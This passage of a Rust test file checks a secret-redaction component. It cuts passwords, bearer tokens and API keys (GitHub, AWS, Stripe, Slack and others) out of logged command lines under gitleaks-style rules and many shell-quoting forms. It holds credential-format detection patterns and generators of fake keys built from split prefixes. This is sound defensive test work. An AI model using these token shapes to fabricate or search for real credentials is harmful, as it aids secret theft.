    fn a_row_kept_before_a_secret_was_recognised_is_cut_when_it_is_shown() {
        // Rows kept under an older set hold what it did not know: it is cut when it is read.
        let token = format!("{}{}", ["gh", "p_"].concat(), body(ALNUM, 36, 25));
        let args = strings(&["tool", &token]);
        assert_eq!(kinds(&Args::stored(&args)), ["gitleaks:github-pat"]);
        assert_eq!(
            Kept::Said.read(&format!("said {token}")).cuts(),
            [("gitleaks:github-pat", 40)]
        );
    }

    #[test]
    fn a_mark_is_never_cut_again() {
        // Whatever kind a mark names, and whatever stands before it, a mark read back stays one
        // cut and nothing around it is cut.
        let set = set().unwrap();
        let mut all: Vec<String> = set.rules.iter().map(|r| r.kind.clone()).collect();
        all.extend([FLAG_VALUE, TOO_LONG, NO_PATTERNS].map(str::to_string));
        for kind in all {
            let m = mark(&kind, 40);
            let stored = strings(&[
                "tool",
                &m,
                &format!("--password={m}"),
                "--token",
                &m,
                &format!("API_KEY={m}"),
            ]);
            let a = Args::stored(&stored);
            assert_eq!(a.cuts().len(), 4, "{kind}: {:?}", a.cuts());
            assert_eq!(a.store(), stored, "{kind}");
            let said = format!("said --password {m}");
            assert_eq!(Kept::Said.read(&said).store(), said);
        }
    }

    #[test]
    fn a_line_longer_than_the_cap_is_withheld_whole_with_a_mark_of_its_own() {
        let long = "x".repeat(LINE_CAP);
        let a = Args::raw(&strings(&["tool", &long]));
        assert_eq!(plain(&a), [mark(TOO_LONG, 4), mark(TOO_LONG, LINE_CAP)]);
        // At the cap it is searched.
        let token = github_token();
        let prefix = &long[..LINE_CAP - "tool =".len() - token.len()];
        let at_cap = format!("{prefix}={token}");
        let a = Args::raw(&strings(&["tool", &at_cap]));
        assert_eq!(
            a.cuts(),
            [Cut {
                argument: 1,
                kind: "gitleaks:github-pat".into(),
                length: token.len(),
            }]
        );
    }

    #[test]
    fn without_a_set_every_argument_is_withheld_whole_and_nothing_is_taken_as_clean() {
        // A set that did not load is the leak's counterpart of false calm: nothing falls back to
        // the text as it was.
        let args = vec![
            vec![Piece::Text("tool".into())],
            Vec::new(),
            vec![Piece::Text("é-x".into())],
        ];
        assert_eq!(
            cut_with(None, args),
            [
                vec![Piece::Cut {
                    kind: NO_PATTERNS.into(),
                    length: 4
                }],
                Vec::new(),
                vec![Piece::Cut {
                    kind: NO_PATTERNS.into(),
                    length: 3
                }],
            ]
        );
        // A row kept cut reads back with its own marks and nothing more.
        let kept = "\\cut{gitleaks:github-pat 40}";
        assert_eq!(
            cut_with(None, vec![parse(kept)]),
            [vec![Piece::Cut {
                kind: "gitleaks:github-pat".into(),
                length: 40
            }]]
        );
        assert!(holds_in(Err("not loaded"), "plain words").is_err());
        assert_eq!(holds_in(set(), "plain words"), Ok(false));
        assert_eq!(holds_in(set(), "--password FakePw11"), Ok(true));
    }

    #[test]
    fn a_set_that_is_not_whole_or_not_as_recorded_or_holds_what_this_build_does_not_read_is_not_loaded()
     {
        assert!(load(GITLEAKS, SUMS, COMMAND_LINE).is_ok());
        let sums = |g: &str, c: &str| {
            format!(
                "{}  command-line.json\n{}  gitleaks/gitleaks.json\n",
                crate::sha256::hex(c.as_bytes()),
                crate::sha256::hex(g.as_bytes())
            )
        };
        // Either file's sum differs from SHA256SUMS, however small the change.
        let changed = GITLEAKS.replacen("Uncovered", "Found", 1);
        assert_ne!(changed, GITLEAKS);
        assert!(load(&changed, SUMS, COMMAND_LINE).is_err());
        assert!(load(&changed, &sums(&changed, COMMAND_LINE), COMMAND_LINE).is_ok());
        let fewer_words = COMMAND_LINE.replacen("\"token\", ", "", 1);
        assert_ne!(fewer_words, COMMAND_LINE);
        assert!(load(GITLEAKS, SUMS, &fewer_words).is_err());
        assert!(load(GITLEAKS, &sums(GITLEAKS, &fewer_words), &fewer_words).is_ok());
        let load = |g: &str, c: &str| load(g, &sums(g, c), c);
        // A rule that would validate a secret over the network, as Kingfisher's and Betterleaks's
        // do, or that holds any key this build does not read.
        let validating = GITLEAKS.replacen("\"id\": ", "\"validate\": \"http\", \"id\": ", 1);
        assert!(load(&validating, COMMAND_LINE).is_err());
        let filtered = GITLEAKS.replacen("\"regexes\": ", "\"filter\": \"x\", \"regexes\": ", 1);
        assert!(load(&filtered, COMMAND_LINE).is_err());
        // A pattern that does not compile, met by a planted secret: it is withheld, not cut.
        let broken = GITLEAKS.replacen("ghp_[0-9a-zA-Z]{36}", "ghp_[0-9a-zA-Z{36}", 1);
        assert_ne!(broken, GITLEAKS);
        assert!(load(&broken, COMMAND_LINE).is_err());
        // A planted secret the set does not cut: here, the rule for `Authorization` is gone.
        let fewer = COMMAND_LINE.replacen("<key>authorization)", "<key>authorisation)", 1);
        assert_ne!(fewer, COMMAND_LINE);
        assert!(load(GITLEAKS, &fewer).is_err());
        let unknown = COMMAND_LINE.replacen("\"about\"", "\"verify\": 1, \"about\"", 1);
        assert!(load(GITLEAKS, &unknown).is_err());
    }

    #[test]
    fn a_line_a_pattern_that_does_not_compile_would_read_is_withheld_whole() {
        // A pattern is compiled at the first line that holds one of its keywords, so a set with
        // one that does not compile loads. A line it would read, in either reading of an
        // exemption, shows nothing, the exemption included; a line it would not read is cut as
        // a whole set cuts it.
        let gitleaks = r#"{"global": {}, "rules": [
            {"id": "broken", "regex": "brk[", "keywords": ["brk"]},
            {"id": "fine", "regex": "q[0-9]+", "keywords": ["zzz"]}]}"#;
        let own = r#"{"about": "", "flag_words": [], "rules": []}"#;
        let set = Set::of(gitleaks, own).unwrap();
        let require_withheld = |args: &[&str]| {
            let cut = cut_with(Some(&set), args.iter().map(|a| text_pieces(a)).collect());
            assert_eq!(cut.len(), args.len());
            for (pieces, arg) in cut.iter().zip(args) {
                let length: usize = pieces
                    .iter()
                    .map(|piece| match piece {
                        Piece::Cut { kind, length } if kind == NO_PATTERNS => *length,
                        _ => panic!("expected a {NO_PATTERNS} cut: {piece:?}"),
                    })
                    .sum();
                assert_eq!(length, arg.chars().count(), "{pieces:?}");
            }
        };
        require_withheld(&["t", "brk zzz q1"]);
        let flag = mark(FLAG_VALUE, 5);
        require_withheld(&["t", &format!("br{flag}k"), &flag]);
        assert_eq!(cut_by(&set, &["t", "zzz q1"]), [(1, "q1".to_string())]);
    }

    #[test]
    fn the_line_the_patterns_read_begins_with_the_first_argument() {
        // The arguments joined by single spaces, as the command line is: a pattern anchored at
        // the line's start reads the first argument, and no other.
        let gitleaks = r#"{"global": {}, "rules": [{"id": "start", "regex": "^st[0-9]+"}]}"#;
        let own = r#"{"about": "", "flag_words": [], "rules": []}"#;
        let set = Set::of(gitleaks, own).unwrap();
        assert_eq!(cut_by(&set, &["st1", "st2"]), [(0, "st1".to_string())]);
    }

    #[test]
    fn an_allowlist_condition_is_or_or_and_in_any_case_and_any_other_is_refused() {
        // As gitleaks reads it; a condition it does not have is a set this build does not read.
        let with = |condition: &str| {
            let gitleaks = format!(
                r#"{{"global": {{}}, "rules": [{{"id": "r", "regex": "q[0-9]+",
                    "allowlists": [{{"condition": "{condition}", "stopwords": ["q1"]}}]}}]}}"#
            );
            Set::of(&gitleaks, r#"{"about": "", "flag_words": [], "rules": []}"#).is_ok()
        };
        assert!(with("or") && with("OR") && with("and") && with("And"));
        assert!(!with("xor"));
    }

    /// What a set of these rules, read as gitleaks reads them, cuts out of `args`: each cut's
    /// argument and text.
    fn cut_by(set: &Set, args: &[&str]) -> Vec<(usize, String)> {
        let a = Args(cut_with(
            Some(set),
            args.iter().map(|a| text_pieces(a)).collect(),
        ));
        let mut out = Vec::new();
        for (argument, (before, after)) in args.iter().zip(&a.0).enumerate() {
            // The text of each cut, from the argument as it was: what stands between the pieces
            // kept.
            let mut at = 0;
            for p in after {
                match p {
                    Piece::Text(t) | Piece::Quoted(t) => at += t.len(),
                    Piece::Cut { length, .. } => {
                        let n: usize = before[at..].chars().take(*length).map(char::len_utf8).sum();
                        out.push((argument, before[at..at + n].to_string()));
                        at += n;
                    }
                }
            }
        }
        out
    }

    #[test]
    fn a_rule_is_read_as_gitleaks_reads_it_keywords_entropy_groups_newlines_and_allowlists() {
        let gitleaks = r##"{
          "global": {"regexes": ["^glob"]},
          "rules": [
            {"id": "gated", "regex": "q[0-9]{3}", "keywords": ["ZZZ"]},
            {"id": "random", "regex": "tok_([a-d]{4})", "entropy": 1.0},
            {"id": "grouped", "regex": "(user)=(pw[0-9]+)", "secretGroup": 2},
            {"id": "first", "regex": "k(z*)(v[0-9]+)"},
            {"id": "lines", "regex": "\nnl[0-9]+\n"},
            {"id": "global", "regex": "glob[0-9]+"},
            {"id": "by-line", "regex": "m[0-9]+",
             "allowlists": [{"regexTarget": "line", "regexes": ["SAFE"]}]},
            {"id": "by-match", "regex": "w=([0-9]+)",
             "allowlists": [{"regexTarget": "match", "regexes": ["^w=0"]}]},
            {"id": "by-secret", "regex": "s=([0-9A-Z]+)",
             "allowlists": [{"regexes": ["^1"]}, {"stopwords": ["777", "Abc"]}]},
            {"id": "both", "regex": "b=[a-z0-9]+",
             "allowlists": [{"condition": "AND", "regexes": ["x"], "stopwords": ["demo"]},
                            {"condition": "AND", "stopwords": ["b=a"], "paths": ["a"]},
                            {"condition": "AND", "stopwords": ["b=c"], "commits": ["a"]},
                            {"condition": "AND"}]},
            {"id": "flat", "regex": "~+"},
            {"id": "byte-after", "regex": "#."},
            {"id": "byte-before", "regex": ".@"},
            {"id": "mark-end", "regex": " 3\\}"}
          ]
        }"##;
        let own = r#"{"about": "", "flag_words": [],
                      "rules": [{"kind": "own", "keywords": [], "regex": "glob[0-9]+"}]}"#;
        let set = Set::of(gitleaks, own).unwrap();
        let c = |args: &[&str]| cut_by(&set, args);
        let one = |s: &str| vec![(1, s.to_string())];
        // A keyword, in any case, is what lets a rule run.
        assert_eq!(c(&["t", "q123"]), []);
        assert_eq!(c(&["t", "zzz q123"]), one("q123"));
        // Entropy at the threshold is not enough; above it is.
        assert_eq!(c(&["t", "tok_aaaa"]), []);
        assert_eq!(c(&["t", "tok_abab"]), []);
        assert_eq!(c(&["t", "tok_abcd"]), one("abcd"));
        // The secret group; else the first group that is not empty.
        assert_eq!(c(&["t", "user=pw12"]), one("pw12"));
        assert_eq!(c(&["t", "kv12"]), one("v12"));
        assert_eq!(c(&["t", "kzv12"]), one("z"));
        // Newlines are trimmed off a match.
        assert_eq!(c(&["t", "a\nnl5\nb"]), one("nl5"));
        // The global allowlist spares gitleaks's rules and not the core's own.
        assert_eq!(
            set.spans(
                "t glob1",
                &Words::new("t glob1", &[(0, 1), (2, 7)], &[]),
                |i| i,
                Some(&[])
            )
            .unwrap()
            .into_iter()
            .map(|s| s.2)
            .collect::<Vec<_>>(),
            ["own"]
        );
        // A line allowlist reads the match's own line.
        assert_eq!(c(&["t", "m1 SAFE"]), []);
        assert_eq!(c(&["t", "m1\nSAFE"]), one("m1"));
        assert_eq!(c(&["t", "SAFE\nm1"]), one("m1"));
        // A match allowlist reads the match; a secret allowlist, the secret; stopwords too.
        assert_eq!(c(&["t", "w=01"]), []);
        assert_eq!(c(&["t", "w=10"]), one("10"));
        assert_eq!(c(&["t", "s=12"]), []);
        assert_eq!(c(&["t", "s=21"]), one("21"));
        assert_eq!(c(&["t", "s=27772"]), []);
        // A stopword is met in the secret whatever the case of either.
        assert_eq!(c(&["t", "s=9ABC9"]), []);
        // AND needs all it names, and paths and commits are never met on a command line; an
        // allowlist that names nothing allows nothing.
        assert_eq!(c(&["t", "b=xdemo"]), []);
        assert_eq!(c(&["t", "b=x"]), one("b=x"));
        assert_eq!(c(&["t", "b=demo"]), one("b=demo"));
        assert_eq!(c(&["t", "b=a"]), one("b=a"));
        assert_eq!(c(&["t", "b=c"]), one("b=c"));
        // Without an entropy, a secret of one character repeated is a secret.
        assert_eq!(c(&["t", "~~~~"]), one("~~~~"));
        // The patterns read bytes; a cut that would split a character takes it whole.
        assert_eq!(c(&["t", "#é"]), one("#é"));
        assert_eq!(c(&["t", "é@"]), one("é@"));
        // Two secrets side by side are two cuts, each of its own kind.
        assert_eq!(c(&["t", "#ab@"]), [(1, "#a".into()), (1, "b@".into())]);
        // A span that ends where a text begins, here inside a mark, leaves the text whole.
        let kept = vec![vec![
            Piece::Cut {
                kind: "k".into(),
                length: 3,
            },
            Piece::Text("ab".into()),
        ]];
        assert_eq!(cut_with(Some(&set), kept.clone()), kept);
    }

    #[test]
    fn a_flag_word_names_a_whole_flag_and_its_value_is_cut_in_every_form_it_takes() {
        let own = r#"{"about": "", "rules": [], "flag_words": [{"source": "t", "words":
                      ["*secret*", "pre*", "*suf", "ab*ba", "c*x*d", "Exact"]}]}"#;
        let set = Set::of(r#"{"global": {}, "rules": []}"#, own).unwrap();
        let c = |args: &[&str]| cut_by(&set, args);
        for (flag, cut) in [
            ("--my-secret-file", true),
            ("--presto", true),
            ("--tsuf", true),
            ("--abba", true),
            ("--abcba", true),
            ("--aba", false),
            ("--cxd", true),
            ("--cd", false),
            ("--exact", true),
            ("--exactly", false),
            ("--EXACT", true),
            ("--p", false),
        ] {
            let want = if cut {
                vec![(2, "v1".to_string())]
            } else {
                vec![]
            };
            assert_eq!(c(&["t", flag, "v1"]), want, "{flag}");
        }
        // The forms of a value: after `=` or `:`, the next token, the next argument; quoted.
        assert_eq!(c(&["t", "--exact=v2"]), [(1, "v2".into())]);
        assert_eq!(c(&["t", "exact:v3"]), [(1, "v3".into())]);
        assert_eq!(c(&["t", "spring.secret.key=v4"]), [(1, "v4".into())]);
        assert_eq!(c(&["sh", "-c", "t --exact v5 x"]), [(2, "v5".into())]);
        assert_eq!(c(&["sh", "-c", "t --exact 'v 6' x"]), [(2, "'v 6'".into())]);
        assert_eq!(
            c(&["sh", "-c", "t --exact=\"v 7\" x"]),
            [(2, "\"v 7\"".into())]
        );
        // A quote never closed runs to the end of its argument.
        assert_eq!(c(&["sh", "-c", "t --exact 'v 8 x"]), [(2, "'v 8 x".into())]);
        // No value: the flag is last, its value is empty, or the next is a flag.
        assert_eq!(c(&["t", "--exact"]), []);
        assert_eq!(c(&["t", "--exact="]), []);
        assert_eq!(c(&["t", "--exact", "-v"]), []);
        assert_eq!(c(&["sh", "-c", "t --exact -v"]), []);
        // A name with a path or a scheme in it is not a flag's, and a word without a dash is no
        // flag.
        assert_eq!(c(&["t", "-v", "/etc/secret:/run/secret:ro"]), []);
        assert_eq!(c(&["t", "secret", "v9"]), []);
        assert_eq!(
            Args::raw(&strings(&["sh", "-c", "mysql --password 'Fake pw 3' db"]))
                .shown(str::to_string),
            [
                "sh",
                "-c",
                "mysql --password \\cut{immunity:flag-value 11} db"
            ]
        );
    }

    /// The arguments shown plainly, and whether any of `words` is left in them.
    fn leaves(args: &[String], words: &[&str]) -> (Vec<String>, Vec<String>) {
        let shown = plain(&Args::raw(args));
        let left = words
            .iter()
            .filter(|w| shown.iter().any(|s| s.contains(*w)))
            .map(|w| w.to_string())
            .collect();
        (shown, left)
    }

    #[test]
    fn a_value_whose_key_begins_its_argument_is_cut_to_the_end_of_that_argument() {
        // One argument a program was given is one word, spaces and all: a value with spaces
        // loses all of it, not only its first word.
        let phrase = ["correct", " horse", " battery", " staple"].concat();
        let words = ["correct", "horse", "battery", "staple"];
        for args in [
            vec!["tool".to_string(), format!("--passphrase={phrase}")],
            vec![
                "openssl".into(),
                "rsa".into(),
                "-passout".into(),
                format!("pass:{phrase}"),
            ],
            vec![
                "docker".into(),
                "run".into(),
                "-e".into(),
                format!("POSTGRES_PASSWORD={phrase}"),
                "img".into(),
            ],
            vec!["env".into(), format!("DB_PASSWORD={phrase}"), "app".into()],
            vec!["tool".into(), format!("--password {phrase}")],
            vec![
                "curl".into(),
                "-H".into(),
                format!("Authorization: Bearer {phrase}"),
                "u".into(),
            ],
            vec!["mysql".into(), format!("-p{phrase}")],
        ] {
            let (shown, left) = leaves(&args, &words);
            assert!(left.is_empty(), "{args:?} -> {shown:?}");
            assert_eq!(shown[0], args[0]);
        }
        assert_eq!(
            plain(&Args::raw(&strings(&[
                "env",
                &format!("DB_PASSWORD={phrase}"),
                "app"
            ]))),
            ["env", "DB_PASSWORD=\\cut{immunity:flag-value 28}", "app"]
        );
    }

    #[test]
    fn a_value_in_any_shell_quoting_leaves_no_part_of_itself_and_a_quoted_name_is_a_name() {
        // A value of three chunks with spaces, quotes, backslashes and newlines between them,
        // written in each quoting a shell takes, after each form of the core's own and after a
        // name in quotes. What the reader cannot follow runs to the end of the argument, so no
        // chunk is ever printed.
        let chunks = [
            ["Qz", "7"].concat(),
            ["Wk", "4"].concat(),
            ["Rm", "2"].concat(),
        ];
        let seps = [" ", "'", "\"", "\\", "$", "\t", "\n"];
        let mut x: u64 = 0x2545f4914f6cdd1d;
        let mut next = |n: usize| {
            x ^= x << 13;
            x ^= x >> 7;
            x ^= x << 17;
            (x % n as u64) as usize
        };
        let single = |s: &str| format!("'{}'", s.replace('\'', "'\"'\"'"));
        let double = |s: &str| {
            let escaped: String = s
                .chars()
                .flat_map(|c| {
                    ("\\\"$`".contains(c).then_some('\\'))
                        .into_iter()
                        .chain([c])
                })
                .collect();
            format!("\"{escaped}\"")
        };
        let backslash = |s: &str| {
            s.chars()
                .map(|c| match c {
                    '\n' => "'\n'".to_string(),
                    c if " \t'\"\\$`".contains(c) => format!("\\{c}"),
                    c => c.to_string(),
                })
                .collect::<String>()
        };
        let ansi = |s: &str| {
            let inner: String = s
                .chars()
                .map(|c| match c {
                    '\\' => "\\\\".to_string(),
                    '\'' => "\\'".to_string(),
                    '\n' => "\\n".to_string(),
                    '\t' => "\\t".to_string(),
                    c => c.to_string(),
                })
                .collect();
            format!("$'{inner}'")
        };
        let mut left = Vec::new();
        for _ in 0..400 {
            let mut secret = chunks[next(3)].clone();
            for _ in 0..2 {
                secret.push_str(seps[next(seps.len())]);
                secret.push_str(&chunks[next(3)]);
            }
            let enc = match next(4) {
                0 => single(&secret),
                1 => double(&secret),
                2 => backslash(&secret),
                _ => ansi(&secret),
            };
            let inner = match next(10) {
                0 => format!("tool --password {enc} next"),
                1 => format!("tool --password={enc} next"),
                2 => format!("cd /x && DB_PASSWORD={enc} tool next"),
                3 => format!("mysql -u root -p{enc} app"),
                4 => format!("curl -H Authorization:{enc} u"),
                5 => format!("tool \"--password\" {enc} next"),
                6 => format!("tool {} next", double(&format!("--password={secret}"))),
                7 => format!("tool {} next", single(&format!("--password={secret}"))),
                8 => format!("x=$(pwd) tool --password {enc} next"),
                _ => format!("curl -d user=a\\&password={enc} u"),
            };
            let args = strings(&["sh", "-c", &inner]);
            let shown = plain(&Args::raw(&args)).join(" ");
            if chunks
                .iter()
                .any(|c| secret.contains(c.as_str()) && shown.contains(c.as_str()))
            {
                left.push(format!("{inner:?} -> {shown:?}"));
            }
        }
        assert!(left.is_empty(), "{} left, first: {}", left.len(), left[0]);
        // Each construct the reader does not follow runs the value to the end of its argument.
        let (a, b) = (["Qz7", "Wk4"].concat(), ["Rm2", "Tx9"].concat());
        for inner in [
            format!("tool --password $(printf {a} {b}) next"),
            format!("tool --password ${{X:-{a} {b}}} next"),
            format!("tool --password \"${{X:-x \"{a} {b}\"}}\" next"),
            format!("tool --password $[{a} {b}] next"),
            format!("tool --password `printf {a} {b}` next"),
            format!("tool --password $'{a} {b}' next"),
            format!("tool --password <(printf {a} {b}) next"),
            format!("tool --password >(tee {a} {b}) next"),
            format!("tool --password '{a} {b}"),
            format!("echo 'x; tool --password {a} {b}"),
            format!("tool '--password {a} {b}"),
            format!("tool --password=-{a}{b} next"),
        ] {
            let (shown, left) = leaves(&strings(&["sh", "-c", &inner]), &[&a, &b]);
            assert!(left.is_empty(), "{inner} -> {shown:?}");
        }
        // Following stops where the construct is, not before: a value before it keeps its end.
        assert_eq!(
            text(&format!("tool --password {a} next '{b}"), str::to_string),
            format!("tool --password \\cut{{immunity:flag-value 6}} next '{b}")
        );
    }

    #[test]
    fn inside_a_longer_text_a_value_is_one_shell_word_with_its_quotes_and_escapes_followed() {
        let pw = ["Hun", "ter2"].concat();
        for (line, shown) in [
            // Quotes and backslash escapes are followed, and what follows the word stays.
            (
                format!("mysql -u root -p'{pw} x' app"),
                "mysql -u root -p\\cut{immunity:mysql-password 11} app".to_string(),
            ),
            (
                format!("tool --password=\"{pw}\\\" x\" db"),
                "tool --password=\\cut{immunity:flag-value 13} db".to_string(),
            ),
            (
                format!("tool --password '{pw}'\"'\"'s x' y"),
                "tool --password \\cut{immunity:flag-value 17} y".to_string(),
            ),
            (
                format!("curl -H 'authorization: bearer \"{pw} x\"' u"),
                "curl -H 'authorization: bearer \\cut{immunity:authorization 12} u".to_string(),
            ),
            (
                format!("tool --password\t{pw} y"),
                "tool --password\t\\cut{immunity:flag-value 7} y".to_string(),
            ),
            (
                format!("export X=1\nTOKEN={pw}\nrun"),
                "export X=1\nTOKEN=\\cut{immunity:flag-value 7}\nrun".to_string(),
            ),
            // Where the quoting cannot be followed, to the end of the argument: a quote never
            // closed, or a backslash no shell needs, as in a mark a source spelled out.
            (
                format!("tool --password '{pw} x y"),
                "tool --password \\cut{immunity:flag-value 12}".to_string(),
            ),
            (
                format!("error: --password=\\cut{{a 1}}{pw} more"),
                "error: --password=\\cut{immunity:flag-value 21}".to_string(),
            ),
        ] {
            let a = Args::raw(&strings(&["sh", "-c", &line]));
            assert_eq!(plain(&a)[2], shown, "{line:?}");
        }
    }

    #[test]
    fn a_name_is_read_with_dash_underscore_and_dot_alike_at_every_boundary_in_its_token() {
        let pw = ["Hun", "ter2!x"].concat();
        for args in [
            vec!["tool", "--api-key", &pw],
            vec!["tool", "--access-token", &pw],
            vec!["tool", "--auth-token", &pw],
            vec!["tool", "--client-secret", &pw],
            vec!["tool", "--TOKEN", &pw],
        ] {
            let (shown, left) = leaves(&strings(&args), &[&pw]);
            assert!(left.is_empty(), "{args:?} -> {shown:?}");
        }
        for arg in [
            format!("GITHUB_TOKEN={pw}"),
            format!("DB_PASS={pw}"),
            format!("--token:{pw}"),
            format!("--from-literal=password={pw}"),
            format!("--set=db.password={pw}"),
            format!("--set=app.token={pw}"),
            format!("--build-arg=NAME_TOKEN={pw}"),
            format!("user=a&password={pw}"),
            format!("https://e.invalid/?access_token={pw}"),
        ] {
            let (shown, left) = leaves(&strings(&["tool", &arg]), &[&pw]);
            assert!(left.is_empty(), "{arg} -> {shown:?}");
        }
        // A word that is only a part of a name is no name of a secret.
        for args in [
            ["tool", "--token-count", "42"],
            ["tool", "--max-tokens", "512"],
            ["tool", "--bypass", "x"],
        ] {
            assert!(Args::raw(&strings(&args)).cuts().is_empty(), "{args:?}");
        }
    }

    #[test]
    fn a_password_in_a_url_is_cut_with_an_empty_user_and_up_to_the_last_at_before_the_host() {
        let pw = ["Hun", "ter2x"].concat();
        for (url, shown) in [
            (
                format!("https://u:Hun@{pw}@h.invalid/r"),
                "https://u:\\cut{detect-secrets:basic-auth 12}@h.invalid/r",
            ),
            (
                format!("https://u:Hun:{pw}@h.invalid/r"),
                "https://u:\\cut{detect-secrets:basic-auth 12}@h.invalid/r",
            ),
            (
                format!("redis://:{pw}@h.invalid:6379/0"),
                "redis://:\\cut{detect-secrets:basic-auth 8}@h.invalid:6379/0",
            ),
        ] {
            assert_eq!(
                plain(&Args::raw(&strings(&["tool", &url])))[1],
                shown,
                "{url}"
            );
        }
    }

    #[test]
    fn a_text_from_a_source_keeps_what_only_looks_like_a_mark_or_an_escape() {
        // Text the collector printed is kept as it is but for its secrets: a broken mark and an
        // escape are text, and its backslashes stay single.
        for s in [
            "\\cut{x}",
            "\\cut{Kind 3}",
            "\\cut{k 3",
            "\\cut{k x}",
            "\\cut{k +3}",
            "\\cut{ 3}",
            "a\\u{41}b",
        ] {
            assert_eq!(text(s, str::to_string), s);
        }
        assert_eq!(
            text("x --password FakePw12 \\cut{k 3}", str::to_string),
            "x --password \\cut{immunity:flag-value 8} \\cut{k 3}"
        );
    }

    #[test]
    fn a_mark_a_source_quotes_cuts_nothing_reads_back_as_text_and_hides_nothing_glued_to_it() {
        // A mark of any kind the set cuts, bare or with its backslash doubled, quoted in the
        // position of a value, with only the quotes and closers that end its word after it, is
        // that value: nothing around it is cut, and it is kept as text, the same after any number
        // of readings. Anything else in the value's reach is cut as for a real value.
        let set = set().unwrap();
        let mut all: Vec<String> = set.rules.iter().map(|r| r.kind.clone()).collect();
        all.extend([FLAG_VALUE, TOO_LONG, NO_PATTERNS].map(str::to_string));
        let glued = ["Hj6", "Wd2", "Nc9", "Ty"].concat();
        for kind in all {
            for m in [mark(&kind, 11), format!("\\{}", mark(&kind, 11))] {
                for s in [
                    format!("ran tool --password {m} other words"),
                    format!("ran tool --password=\"{m}\", then"),
                    format!("args: [\"--password\",\"{m}\"]"),
                    format!("ran --password '{m}' next"),
                    format!("ran Authorization: Bearer {m} then"),
                ] {
                    let t = Text::source(&s);
                    assert_eq!(t.cuts(), Vec::new(), "{s}");
                    assert_eq!(t.shown(str::to_string), s);
                    let kept = t.store();
                    assert_eq!(kept, s.replace('\\', "\\u{5c}"));
                    assert_eq!(Kept::Said.read(&kept).store(), kept, "{s}");
                }
                let fv = "\\cut{immunity:flag-value 11}";
                for (s, cut) in [
                    (
                        format!("ran tool --password {m}{glued} other words"),
                        format!("ran tool --password {m}{fv} other words"),
                    ),
                    (
                        format!("ran tool --password {glued}{m} other words"),
                        format!("ran tool --password {fv}{m} other words"),
                    ),
                    (
                        format!("ran https://u:{m}{glued}@h.invalid/r"),
                        format!(
                            "ran https://u:{m}\\cut{{detect-secrets:basic-auth 11}}@h.invalid/r"
                        ),
                    ),
                    (
                        format!("ran --password '' then {m} words"),
                        format!("ran --password \\cut{{immunity:flag-value 2}} then {m} words"),
                    ),
                    // A mark in a name is no part of it, after what is not followed too.
                    (
                        format!("ran $(cat f) --pass{m}word={glued}"),
                        format!("ran $(cat f) --pass{m}word={fv}"),
                    ),
                    // Where the shell word cannot be followed, the value runs to the end of the
                    // argument, mark or no mark.
                    (
                        format!("ran $(cat f) --password {m} other words"),
                        format!("ran $(cat f) --password {m}\\cut{{immunity:flag-value 12}}"),
                    ),
                    // With its key beginning the argument, the value is the rest of the
                    // argument, whatever it begins with.
                    (
                        format!("--password {m} more words"),
                        format!("--password {m}\\cut{{immunity:flag-value 11}}"),
                    ),
                    // A JSON string closed after the mark goes on in the same word, so the
                    // rest of that word is cut, as it would be after a real value.
                    (
                        format!("\"Authorization: Bearer {m}\",\"other\""),
                        format!("\"Authorization: Bearer {m}\\cut{{immunity:authorization 9}}"),
                    ),
                    (
                        format!("ran [\"Authorization: Bearer {m}\"],\"b\":\"rest\" words"),
                        format!(
                            "ran [\"Authorization: Bearer {m}\\cut{{immunity:authorization 13}} words"
                        ),
                    ),
                    (
                        format!("--password {glued}{m} more words"),
                        format!("--password {fv}{m}{fv}"),
                    ),
                ] {
                    assert_eq!(Text::source(&s).shown(str::to_string), cut);
                }
            }
        }
        // A value of punctuation alone is cut; only one with a mark in it is already cut.
        assert_eq!(
            text("ran --password !@#%^ next", str::to_string),
            "ran --password \\cut{immunity:flag-value 5} next"
        );
        // A kind written out as the core prints it in a list of cuts is a word, not a name.
        let listed = r#"{"argument":2,"kind":"detect-secrets:basic-auth","length":11}"#;
        assert_eq!(text(listed, str::to_string), listed);
        // A mark of a kind the set does not cut is text, read as text is.
        assert_eq!(
            text(
                &format!("ran --password \\cut{{forged 3}}{glued}"),
                str::to_string
            ),
            "ran --password \\cut{immunity:flag-value 25}"
        );
    }

    /// A family of secrets: its name, and a secret of its shape for each seed.
    type Family = (&'static str, Box<dyn Fn(u64) -> String>);

    /// The families of secrets the generated texts hold, each built from parts.
    fn families() -> Vec<Family> {
        vec![
            (
                "aws",
                Box::new(|s| {
                    format!(
                        "{}{}",
                        ["AK", "IA"].concat(),
                        body("ABCDEFGHIJKLMNOPQRSTUVWXYZ234567", 16, s)
                    )
                }),
            ),
            (
                "gcp",
                Box::new(|s| {
                    format!(
                        "{}{}",
                        ["AI", "za"].concat(),
                        body(&format!("{ALNUM}_-"), 35, s)
                    )
                }),
            ),
            (
                "stripe",
                Box::new(|s| format!("{}{}", ["sk", "_live_"].concat(), body(ALNUM, 24, s))),
            ),
            (
                "npm",
                Box::new(|s| format!("{}{}", ["np", "m_"].concat(), body(LOWER, 36, s))),
            ),
            (
                "jwt",
                Box::new(|s| {
                    format!(
                        "{}{}.{}{}.{}",
                        ["ey", "J"].concat(),
                        body(ALNUM, 20, s),
                        ["ey", "J"].concat(),
                        body(ALNUM, 20, s + 1),
                        body(ALNUM, 20, s + 2)
                    )
                }),
            ),
            (
                "ghp",
                Box::new(|s| format!("{}{}", ["gh", "p_"].concat(), body(ALNUM, 36, s))),
            ),
            (
                "gitlab",
                Box::new(|s| format!("{}{}", ["gl", "pat-"].concat(), body(ALNUM, 20, s))),
            ),
            (
                "slack",
                Box::new(|s| {
                    format!(
                        "{}{}-{}-{}",
                        ["xo", "xb-"].concat(),
                        body("0123456789", 12, s),
                        body("0123456789", 12, s + 1),
                        body(ALNUM, 24, s + 2)
                    )
                }),
            ),
            (
                "sendgrid",
                Box::new(|s| {
                    format!(
                        "{}{}.{}",
                        ["SG", "."].concat(),
                        body(ALNUM, 22, s),
                        body(ALNUM, 43, s + 1)
                    )
                }),
            ),
            (
                "password",
                Box::new(|s| format!("Fk{}", body(ALNUM, 12, s))),
            ),
        ]
    }

    /// Where a secret goes, as text before and after; `true` when the key begins the text, so
    /// the value is the rest of it.
    const GRAMMARS: [(&str, &str, bool); 13] = [
        ("ran tool --password=", " next", false),
        ("ran tool --password ", " next", false),
        ("--password=", " more words", true),
        ("--password ", " more words", true),
        ("ran curl -H \"Authorization: Bearer ", "\" next", false),
        ("Authorization: Bearer ", " then", true),
        ("ran https://u:", "@h.invalid/r", false),
        ("ran aws_creds = ", "", false),
        ("{\"api_key\": \"", "\"}", false),
